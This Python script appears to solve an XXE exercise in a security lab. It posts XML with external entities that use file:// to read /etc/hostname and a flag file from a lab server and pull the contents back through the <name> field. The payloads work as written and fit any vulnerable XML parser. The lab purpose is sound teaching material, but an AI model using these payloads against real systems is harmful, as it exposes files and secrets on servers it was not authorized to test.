"""22 XXE: an external entity pointing at a local file, echoed back through <name>."""
from pathlib import Path
import requests
from common import BASE, step, show, find_flag, done

URL = f"{BASE}/xml/import"
FLAG_FILE = (Path(__file__).resolve().parent.parent / "secret" / "xxe_flag.txt").as_posix()

step("Normal use")
r = requests.post(URL, data="<items><name>widget</name></items>")
show("normal", r.text)

step("Internal entity: does the parser expand DTD entities at all?")
xml = '<?xml version="1.0"?><!DOCTYPE d [<!ENTITY t "expanded!">]><items><name>&t;</name></items>'
show("internal entity", requests.post(URL, data=xml).text)

step("External entity with file://")
for target in ["/etc/hostname", FLAG_FILE]:
    xml = (f'<?xml version="1.0"?><!DOCTYPE d [<!ENTITY x SYSTEM "file://{target}">]>'
           f"<items><name>&x;</name></items>")
    r = requests.post(URL, data=xml)
    show(target, r.text)
done(find_flag(r.text))
